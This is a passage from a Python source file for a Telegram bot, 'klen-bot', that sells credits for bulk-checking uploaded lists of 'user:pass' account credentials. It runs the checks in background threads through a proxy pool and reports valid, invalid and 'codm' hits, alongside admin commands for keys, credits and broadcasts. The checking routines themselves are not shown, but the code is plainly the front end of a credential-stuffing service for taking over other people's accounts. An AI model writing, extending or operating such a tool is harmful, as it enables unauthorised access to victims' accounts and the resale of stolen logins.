            pass
        return
    action = c.data.split(':', 1)[1]
    try:
        bot.answer_callback_query(c.id)
    except Exception:
        pass
    if action == 'panel':
        cmd_panel(c.message)
        return
    hints = {
        'gen':    'send <code>/gen credits [count]</code>',
        'addcr':  'send <code>/addcredits uid amount</code>',
        'users':  'send <code>/users</code>',
        'stats':  'send <code>/stats</code>',
        'revoke': 'send <code>/revoke KEY</code>',
        'bc':     'send <code>/broadcast text</code>',
    }
    bot.send_message(c.message.chat.id, '▸ ' + hints.get(action, ''))

@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith('bulk:'))
def cb_bulk(c):
    chat = c.message.chat.id
    action = c.data.split(':', 1)[1]
    st = pop_state(chat)
    if action == 'no':
        try:
            bot.answer_callback_query(c.id, 'cancelled')
        except Exception:
            pass
        try:
            bot.edit_message_reply_markup(chat, c.message.message_id, reply_markup=None)
        except Exception:
            pass
        return

    accounts = st.get('accounts') or []
    if not accounts:
        try:
            bot.answer_callback_query(c.id, 'session expired')
        except Exception:
            pass
        return

    uid = str(c.from_user.id)
    cost = int(st.get('cost') or 0)
    if cost and not db_take_credits(uid, cost):
        try:
            bot.answer_callback_query(c.id, 'insufficient credits')
        except Exception:
            pass
        return

    try:
        bot.answer_callback_query(c.id, 'started')
    except Exception:
        pass
    try:
        bot.edit_message_text(
            progress_text(0, len(accounts),
                          {'valid': 0, 'invalid': 0, 'error': 0, 'codm': 0, 'clean': 0},
                          0.0),
            chat, c.message.message_id,
        )
    except Exception:
        pass
    threading.Thread(
        target=run_bulk,
        args=(chat, c.message.message_id, uid, accounts),
        daemon=True,
    ).start()

@bot.message_handler(content_types=['document'])
def on_document(m):
    st = peek_state(m.chat.id)
    if st.get('awaiting') != 'bulk_file':
        bot.reply_to(m, 'send /bulk first, then upload a .txt file')
        return

    doc = m.document
    fname = (doc.file_name or '').lower()
    if not fname.endswith('.txt'):
        bot.reply_to(m, 'only <code>.txt</code> files')
        return

    try:
        fi = bot.get_file(doc.file_id)
        data = bot.download_file(fi.file_path)
    except Exception as e:
        bot.reply_to(m, f'download failed: {esc(e)}')
        return

    accounts = [t for line in data.decode('utf-8', errors='ignore').splitlines()
                if (t := _clean_line(line))]
    if not accounts:
        bot.reply_to(m, 'no valid <code>user:pass</code> lines')
        return

    uid = uid_of(m)
    db_ensure_user(uid)
    admin = is_admin(uid)
    cost = 0 if admin else len(accounts) * CREDITS_PER_CHECK
    have = get_credits(uid)
    if not admin and cost > have:
        bot.reply_to(
            m,
            f'⛔ insufficient credits — need {fmt_int(cost)}, have {fmt_int(have)}',
        )
        return

    set_state(m.chat.id, awaiting=None, accounts=accounts, cost=cost)
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton(f'✔ Start  ({fmt_int(cost)} cr)', callback_data='bulk:go'),
        types.InlineKeyboardButton('✖ Cancel', callback_data='bulk:no'),
    )
    bot.reply_to(
        m,
        f'<b>📦 Bulk ready</b>\n'
        f'accounts: {fmt_int(len(accounts))}\n'
        f'cost:     {fmt_int(cost)} cr\n'
        f'balance:  {fmt_int(have)} cr',
        reply_markup=mk,
    )

@bot.message_handler(func=lambda m: True, content_types=['text'])
def on_text(m):
    if m.text.startswith('/'):
        return
    st = peek_state(m.chat.id)
    aw = st.get('awaiting')
    if aw == 'check':
        pop_state(m.chat.id)
        do_check(m, m.text.strip())
        return
    if aw == 'redeem':
        pop_state(m.chat.id)
        _do_redeem(m, m.text.strip())
        return
    bot.reply_to(m, 'send /help for commands')


# ── Entrypoint ─────────────────────────────────────────────────────────
def _main() -> None:
    init_db()
    print('◈ klen-bot booting (single file)')
    print(f'  admins:      {sorted(ADMIN_USERS)}')
    print(f'  pool:        {CM.size()} seeds')
    print(f'  proxies:     {PM.size()}')
    print(f'  cost/check:  {CREDITS_PER_CHECK}')
    bot.infinity_polling(skip_pending=True, timeout=30)


if __name__ == '__main__':
    _main()
